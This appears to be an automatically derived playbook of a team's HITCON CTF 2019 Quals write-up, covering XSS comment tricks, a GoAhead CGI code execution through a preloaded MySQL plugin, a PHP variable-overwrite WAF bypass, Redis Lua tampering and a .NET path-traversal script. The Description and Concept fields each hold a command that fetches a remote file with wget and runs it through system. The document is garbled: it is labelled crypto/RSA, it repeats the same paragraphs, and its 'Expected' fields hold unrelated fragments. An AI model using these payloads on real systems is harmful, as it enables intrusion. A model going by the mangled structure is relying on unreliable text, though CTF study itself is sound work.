# HITCON CTF 2019 Quals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9C8E819DC7E35F4F`
> Repository: balsn/ctf_writeup
> Original path: 20191012-hitconctfquals/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20191012-hitconctfquals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20191012 Hitconctfquals
**Difficulty:** 

## Description

r$x="wget kaibro.tw/yy -O /tmp/kaibro",system$x# 2>./tmp/kaibro.thtml ./tmp/kaibro.thtml  <REDACTED_FLAG>

## Concept

r$x="wget kaibro.tw/yy -O /tmp/kaibro",system$x# 2>./tmp/kaibro.thtml ./tmp/kaibro.thtml  <REDACTED_FLAG>

## Objective

Reproduce the documented solution for HITCON CTF 2019 Quals and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bounty Pl33z
- Bounty Pl33z (command 2)
- Bounty Pl33z (command 3)
- GoGo PowerSQL

## Tools

curl, wget, python, pwntools, gdb, file, wireshark, ida, pycryptodome

## Phases

### analysis: Bounty Pl33z

This is a XSS challenge. The source code is here. For quotes, if they appear more than once, they will be removed. The most tricky part is if the string we inject includes a double quote. For example, "+alert(1) Undoubtedly the orange.ctf" will throw syntax error. At that time, I could not come out of any useful payload to comment out orange.ctf". Therefore I decided to fuzz/brute-force 3 characters: The output really surprised me. The following are all valid js comment syntax: The first shebang

Documented artifact:
window.parent.postMessage(
                data, 
"https://"+alert(1)".orange.ctf"
);

**Expected:** output really surprised me.

### analysis: Bounty Pl33z (command 2)

This is a XSS challenge. The source code is here. For quotes, if they appear more than once, they will be removed. The most tricky part is if the string we inject includes a double quote. For example, "+alert(1) Undoubtedly the orange.ctf" will throw syntax error. At that time, I could not come out of any useful payload to comment out orange.ctf". Therefore I decided to fuzz/brute-force 3 characters: The output really surprised me. The following are all valid js comment syntax: The first shebang

```javascript
for (let j = 0; j < 128; j++) {
    for (let k = 0; k < 128; k++) {
      for (let l = 0; l < 128; l++) {
        if (j == 34 || k ==34 || l ==34)
          continue;
        if (j == 0x0a || k ==0x0a || l ==0x0a)
          continue;
        if (j == 0x0d || k ==0x0d || l ==0x0d)
          continue;
        if (j == 0x3c || k ==0x3c || l ==0x3c)
          continue;
        if (
           (j == 47 && k == 47)
           ||(k == 47 && l == 47)
          )
          continue;
    try {
        var cmd = String.fromCharCode(j) + String.fromCharCode(k) + String.fromCharCode(l) + 'a.orange.ctf"';
        eval(cmd);
    } catch(e) {
        var err = e.toString().split('\n')[0].split(':')[0];
        if (err === 'SyntaxError' || err === "ReferenceError")
          continue
        err = e.toString().split('\n')[0]
    }
       console.log(err,cmd);
    }
    }
  }
```

**Expected:** output really surprised me.

### analysis: Bounty Pl33z (command 3)

This is a XSS challenge. The source code is here. For quotes, if they appear more than once, they will be removed. The most tricky part is if the string we inject includes a double quote. For example, "+alert(1) Undoubtedly the orange.ctf" will throw syntax error. At that time, I could not come out of any useful payload to comment out orange.ctf". Therefore I decided to fuzz/brute-force 3 characters: The output really surprised me. The following are all valid js comment syntax: The first shebang

Documented artifact:
#!a.orange.ctf"
-->a.orange.ctf"

**Expected:** output really surprised me.

### analysis: GoGo PowerSQL

The sever is running GoAhead v4.0.0 + CGI + mysql. The CGI program will read MySQL host ip from a config file, and there is a BSS overflow which we can overwrite the MySQL host ip. However, the characters are limited in alphabets only. Therefore we decided to exploit the webserver itself. We checked the CVE-2017-17562 on older GoAhead webservers. There is also a good article describing this vulnerability. Although it's fixed on 4.0.0, reading it should help me exploit this webserver. Surprising

```text
// gcc -shared -fPIC cmd.c -o cmd.so

#define _GNU_SOURCE

#include 
#include 
#include 

extern char** environ;

__attribute__ ((__constructor__)) void preload (void)
{
    system(getenv("CMD"));
}
```

**Expected:** LIBMYSQL_PLUGINS 	Client plugins to preload.

### analysis: GoGo PowerSQL (command 2)

The sever is running GoAhead v4.0.0 + CGI + mysql. The CGI program will read MySQL host ip from a config file, and there is a BSS overflow which we can overwrite the MySQL host ip. However, the characters are limited in alphabets only. Therefore we decided to exploit the webserver itself. We checked the CVE-2017-17562 on older GoAhead webservers. There is also a good article describing this vulnerability. Although it's fixed on 4.0.0, reading it should help me exploit this webserver. Surprising

Documented artifact:
CMD="yes" LIBMYSQL_PLUGIN_DIR=`pwd` LIBMYSQL_PLUGINS="cmd.so" QUERY_STRING="name=a" ./query

**Expected:** LIBMYSQL_PLUGINS 	Client plugins to preload.

### analysis: GoGo PowerSQL (command 3)

The sever is running GoAhead v4.0.0 + CGI + mysql. The CGI program will read MySQL host ip from a config file, and there is a BSS overflow which we can overwrite the MySQL host ip. However, the characters are limited in alphabets only. Therefore we decided to exploit the webserver itself. We checked the CVE-2017-17562 on older GoAhead webservers. There is also a good article describing this vulnerability. Although it's fixed on 4.0.0, reading it should help me exploit this webserver. Surprising

```cpp
int FN_REFLEN = 512;
char dlpath[FN_REFLEN + 1];
strxnmov(dlpath, sizeof(dlpath) - 1, plugindir, "/", name, ".so", NullS);

char *strxnmov(char *dst, size_t len, const char *src, ...) {
  va_list pvar;
  char *end_of_dst = dst + len;

  va_start(pvar, src);
  while (src != NullS) {
    do {
      if (dst == end_of_dst) goto end;
    } while ((*dst++ = *src++));
    dst--;
    src = va_arg(pvar, char *);
  }
end:
  *dst = 0;
  va_end(pvar);
  return dst;
}
```

**Expected:** LIBMYSQL_PLUGINS 	Client plugins to preload.

### analysis: Overwrite varibles

The first part is to overwrite PHP varibles. Let's focus on this code: It will extract GET and POST parameters and simply create a PHP varaible and assign to it. However, the annoying WAF will block any attempt to create any varaible starting with MY_. @kaibro found the trick here: the for-each loop firstly parses _GET and then _POST. What if we name our varaible as _POST and put it in _GET? It will parse this one in _GET and add our varaible into _POST! Reference (in Simplified Chinese).

```php
foreach($_REQUEST as $k=>$v) {
        if( strlen($k) > 0 && preg_match('/^(FLAG|MY_|TEST_|GLOBALS)/i',$k)  )
            exit('Shame on you');
    }
    
    foreach(Array('_GET','_POST') as $request) {
        foreach($$request as $k => $v) ${$k} = str_replace(str_split("[]{}=.'\""), "", $v);
    }
```

### analysis: Overwrite varibles (command 2)

The first part is to overwrite PHP varibles. Let's focus on this code: It will extract GET and POST parameters and simply create a PHP varaible and assign to it. However, the annoying WAF will block any attempt to create any varaible starting with MY_. @kaibro found the trick here: the for-each loop firstly parses _GET and then _POST. What if we name our varaible as _POST and put it in _GET? It will parse this one in _GET and add our varaible into _POST! Reference (in Simplified Chinese).

Documented artifact:
example.com/?_POST[guess]=123

# First, parse $_GET
$_POST = Array("guess" => 123);

# Second, parse $_POST, which has been overwritten previously
$guess = 123;

### analysis: Redis and Lua

Thus, we can control the $MY_SET_COMMAND now. The next target is the redis server and Lua interpreter. We have to somehow find an approach to predict the random value. The PHP code seems to use phpredis library. We could probably inject command in rawCommand function call, but our objective is in the Lua interpreter. Let's gather some information for this Lua interpreter in Redis. 1. Redis uses the same Lua interpreter to run all the commands. 2. sandboxing: Lua interpreter in Redis is sandboxed

Documented artifact:
http://{target_ip}/luatic.php?token=<REDACTED_SECRET>

**Expected:** eval "function math:random() return 87 end" 0

### analysis: Redis and Lua (command 2)

Thus, we can control the $MY_SET_COMMAND now. The next target is the redis server and Lua interpreter. We have to somehow find an approach to predict the random value. The PHP code seems to use phpredis library. We could probably inject command in rawCommand function call, but our objective is in the Lua interpreter. Let's gather some information for this Lua interpreter in Redis. 1. Redis uses the same Lua interpreter to run all the commands. 2. sandboxing: Lua interpreter in Redis is sandboxed

Documented artifact:
http://{target_ip}/luatic.php?token=<REDACTED_SECRET>

**Expected:** eval "function math:random() return 87 end" 0

### analysis: Buggy .NET

flag is in the C:\FLAG.txt Thus we need to bypass .. restriction to read files. And in one year ago, I have read @irsdl's .NET WAF Bypass slide: https://www.slideshare.net/SoroushDalili/waf-bypass-techniques-using-http-standard-and-web-servers-behaviour The example code in the slide is almost same as this challenge. We just need to throw an exception when we use Request.Form["filename"] first time. But I tried a lot of charset tricks (IBM500, IBM037, ...) and it never throw any exception. So I s

Documented artifact:
public NameValueCollection Form {
    get {
        EnsureForm();

        if (_flags[needToValidateForm]) {
            _flags.Clear(needToValidateForm);
            ValidateHttpValueCollection(_form, RequestValidationSource.Form);
        }

        return _form;
    }
}

**Expected:** from pwn import *
import urllib

encoding = "utf-8"

r = remote("{target_ip}", 80)

s = 'filename'
print(s)
res1 = (urllib.quote_plus(s.encode(encoding)))
l1 = len(res1)

#s = 'web.config'
s = '../../../../FLAG.txt'
print(s)
res2 = (urllib.quote_plus(s.encode(encoding)))
l2 = len(res2)

print(res1 + "=" + res2)
print("Length: ", l1 + l2 + 1)

s = "alert(123)"
shit = "&x=" + urllib.quote_plus(s.encode(encoding))

payload = '''GET / HTTP/1.1
Host: {target_ip}
Content-Type: application/x-www-form-urlencoded
Content-Length: {}

{}'''.format(l1 + l2 + 1 + len(shit), res1 + "=" + res2 + shit).replace("\n", "\r\n")

r.send(payload)

r.interactive()

## Failed Approaches / Negative Results

- snprintf overwrite: The SQL query is built using snprintf, but we can overwrite the last single quote here. The query will become select * from users where name like '%aaaaaa% which leads to SQL error. However, this is useless......
- Using GoAhead 1-day or CVEs: like embedthis/goahead Issue 264 and 285, but I feel like they are not actually exploitable. (and I don't have any pwn skills)
- brute-force the temp filename to become foobar.so: The webserver will create a tempfile for stdio/out. However, the filename, especially the extension, is not controllable. Check the source code here.
- Using existing library *.so on the server with environment variables to RCE: The only interesting library is libmemusage. Loading this library shows the memory usage of the program. However they don't seem to be useful here.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20191012-hitconctfquals/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20191012-hitconctfquals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
